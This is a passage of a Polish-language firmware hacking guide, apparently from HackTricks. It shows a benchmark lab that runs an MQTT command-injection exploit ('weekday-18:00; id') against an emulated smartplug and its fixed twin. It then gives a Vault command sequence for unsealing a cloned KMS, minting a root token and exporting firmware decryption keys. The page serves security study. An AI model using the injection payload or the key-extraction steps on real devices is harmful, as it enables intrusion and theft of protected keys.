FIRMWARE=smartplug-cwe078-os-command-injection docker compose run --rm yocto
./scripts/build-all.sh --only-fixed --firmware smartplug-cwe078-os-command-injection-fixed
FIRMWARE=smartplug-cwe078-os-command-injection ./scripts/run-qemu.sh
# In a second terminal while the guest is running:
python3 scripts/exploit-mqtt-maintenance.py smartplug relay-schedule 'weekday-18:00; id'
# Stop the first guest, then boot the twin and repeat the client command.
FIRMWARE=smartplug-cwe078-os-command-injection-fixed ./scripts/run-qemu.sh
```

Informacje o innych identyfikatorach obrazów i klientach testowych dla konkretnych protokołów znajdziesz w przewodniku po ładunkach urządzeń benchmarku. Przypadek syntetycznego sterownika PLC przekierowuje port Modbus/TCP gościa `502` na port hosta `1502`; strony poświęcone [Modbusowi](../../network-services-pentesting/pentesting-modbus.md) i [MQTT](../../network-services-pentesting/1883-pentesting-mqtt-mosquitto.md) opisują podstawowe protokoły.<sup>[[17]](#references)</sup>

## <span class="translation-source-anchor" id="recovering-firmware-decryption-keys-from-embedded-kmsvault-state"></span>Odzyskiwanie kluczy deszyfrujących oprogramowanie układowe ze stanu wbudowanego KMS/Vault

Gdy obraz aktualizacji zawiera niewielką ilość metadanych w postaci jawnej oraz duży blok o wysokiej entropii, przed próbami łamania zabezpieczeń przeprowadź analizę kontenera:<sup>[[1]](#references)</sup>

- Zrzucaj nagłówki, przesunięcia i granice wierszy za pomocą `hexdump`, `xxd`, `strings -tx`, `base64 -d` i `binwalk -E`.
- `Salted__` zwykle oznacza format OpenSSL `enc`: następne 8 bajtów to sól, a pozostałe bajty to szyfrogram.
- Pole Base64, które po dekodowaniu ma dokładnie `256` bajtów, mocno sugeruje, że masz do czynienia z szyfrogramem RSA-2048, który zawiera losowe hasło/klucz sesji oprogramowania układowego.
- Odłączony materiał PGP w tym samym pliku często służy wyłącznie do ochrony autentyczności; nie zakładaj, że jest mechanizmem zapewniającym poufność.

Jeśli statyczne wyszukiwanie kluczy (`grep`, `strings`, wyszukiwanie PEM/PGP) nie przynosi rezultatów, przeanalizuj **operacyjną ścieżkę deszyfrowania** , zamiast szukać wyłącznie kluczy prywatnych:

- Zdekompiluj plik binarny aktualizatora / systemu zarządzania i prześledź, który element odczytuje zaszyfrowany obiekt blob, który program pomocniczy/interfejs API go odszyfrowuje oraz jaką logiczną nazwę klucza żąda.
- Przeszukaj wyodrębniony główny system plików w poszukiwaniu stanu KMS (`vault/`, `transit/`, `pkcs11`, `keystore`, `sealed-secrets`), a także plików jednostek i skryptów inicjalizacyjnych.
- Traktuj tekst jawny `vault operator unseal ...`, klucze odzyskiwania, tokeny rozruchowe lub lokalne skrypty automatycznego odpieczętowywania KMS jako odpowiedniki materiału klucza prywatnego.

Jeśli urządzenie zawiera oryginalny plik binarny Vault i zaplecze pamięci masowej, odtworzenie tego środowiska jest zwykle łatwiejsze niż ponowne implementowanie wewnętrznych mechanizmów Vault:

```bash
vault server -config=/tmp/vault.hcl
vault operator unseal <share1>
vault operator unseal <share2>
vault operator unseal <share3>

OTP=$(vault operator generate-root -generate-otp)
INIT=$(vault operator generate-root -init -otp="$OTP" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
NONCE=$(printf '%s\n' "$INIT" | awk '/Nonce/ {print $2}')
vault operator generate-root -nonce="$NONCE" "<share1>"
vault operator generate-root -nonce="$NONCE" "<share2>"
FINAL=$(vault operator generate-root -nonce="$NONCE" "<share3>" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
TOKEN=$(vault operator generate-root -decode="$(printf '%s\n' "$FINAL" | awk '/Root Token/ {print $3}')" -otp="$OTP")
```

Mając uprawnienia roota w sklonowanym KMS:

- Ustaw klucze transit jako możliwe do eksportu wyłącznie w izolowanym klonie: `vault write transit/keys/<name>/config exportable=true`
- Wyeksportuj klucz deszyfrujący: `vault read transit/export/encryption-key/<name>`
- Wypróbuj odzyskany klucz RSA z dokładną parą dopełnienia/skrótu używaną przez KMS. Nieudane odszyfrowanie PKCS#1 v1.5 i nieudane domyślne odszyfrowanie OAEP **nie** dowodzą, że klucz jest nieprawidłowy; wiele przepływów opartych na Vault używa OAEP z SHA-256, podczas gdy popularne biblioteki domyślnie stosują SHA-1.
- Jeśli zawartość zaczyna się od `Salted__`, odtwórz dokładnie KDF OpenSSL używany przez producenta (`EVP_BytesToKey`, często MD5 w starszych urządzeniach), zanim spróbujesz deszyfrowania AES-CBC.

To zmienia problem „zaszyfrowanego oprogramowania układowego” w bardziej ogólne zagadnienie: **odzyskaj klucze operacyjne po stronie urządzenia, a następnie odtwórz offline dokładne parametry odszyfrowywania i KDF**.

## <span class="translation-source-anchor" id="training-and-certifications"></span>Szkolenia i certyfikaty

- [https://www.attify-store.com/products/offensive-iot-exploitation](https://www.attify-store.com/products/offensive-iot-exploitation)

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Łamanie zabezpieczeń oprogramowania układowego z Claude: umiejętności na poziomie seniora, samodzielność na poziomie juniora](https://bishopfox.com/blog/cracking-firmware-with-claude-senior-level-skill-junior-level-autonomy)
- [2] [Metodyka testowania bezpieczeństwa oprogramowania układowego](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [3] [Praktyczne hakowanie IoT: kompletny przewodnik po atakowaniu Internetu rzeczy](https://www.amazon.co.uk/Practical-IoT-Hacking-F-Chantzis/dp/1718500904)
- [4] [Wykorzystywanie luk typu zero-day w porzuconym sprzęcie – blog Trail of Bits](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [5] [Jak inteligentne urządzenie za 20 dolarów dało mi dostęp do twojego domu](https://bishopfox.com/blog/how-a-20-smart-device-gave-me-access-to-your-home)
- [6] [Teraz widzisz mi: teraz jesteś przejęty](https://labs.taszk.io/articles/post/nowyouseemi/)
- [7] [Synacktiv — wykorzystanie gniazda ładowania w złączu ściennym Tesla Wall Connector — część 2: obejście ochrony przed downgrade'em](https://www.synacktiv.com/en/publications/exploiting-the-tesla-wall-connector-from-its-charge-port-connector-part-2-bypassing)
- [8] [Niech zacznie migać: zdalne wykorzystanie Philips Hue Bridge](https://www.synacktiv.com/en/publications/make-it-blink-over-the-air-exploitation-of-the-philips-hue-bridge.html)
- [9] [ROOT Tesla OS na QEMU, część 1: rozpakowywanie](https://cn0xroot.wordpress.com/2026/09/19/root-tesla-os-on-qemu-part-1-unpacking)
- [10] [Dokumentacja jądra Linuksa — dm-linear](https://docs.kernel.org/admin-guide/device-mapper/linear.html)
- [11] [ROOT Tesla OS na QEMU, część 2: debugowanie i naprawianie](https://cn0xroot.wordpress.com/2026/09/20/root_tesla_os_on_qemu_part_2_debugging_fixing)
- [12] [Hasła BIOS-u firmy Dell: słabe szyfrowanie XOR umożliwia odzyskanie z pamięci SPI Flash (CVE-2026-40639)](https://mdsec.co.uk/2026/07/dell-bios-passwords-weak-xor-encryption-allows-recovery-from-spi-flash-cve-2026-40639)
- [13] [R3n5k1/dellpwn — narzędzia do odzyskiwania haseł BIOS-u firmy Dell](https://github.com/R3n5k1/dellpwn)
- [14] [VoidStar Security — odświeżenie wiedzy o hakowaniu sprzętu, część 2](https://voidstarsec.com/blog/brushing-up-part-2)
- [15] [Jak i dlaczego zhakowaliśmy portfel sprzętowy Cypherock: cała historia](https://www.darknavy.org/blog/how_and_why_we_hacked_cypherock_hardware_wallet_the_full_story/)
- [16] [Plik README IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)
- [17] [Scenariusze urządzeń natywnych i ładunki IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/device-payloads.md)
- [18] [Poprawione bliźniaki IoTPwnBench i przewodnik tworzenia oprogramowania układowego](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/adding-a-firmware.md)
- [19] [Skrypt wyboru kompilacji IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/scripts/build-all.sh)
- [20] [Hakowanie przenośnej konsoli My Arcade Contra — część II](https://trustedsec.com/blog/hacking-the-my-arcade-contra-pocket-player-part-ii)

{{#include ../../banners/hacktricks-training.md}}
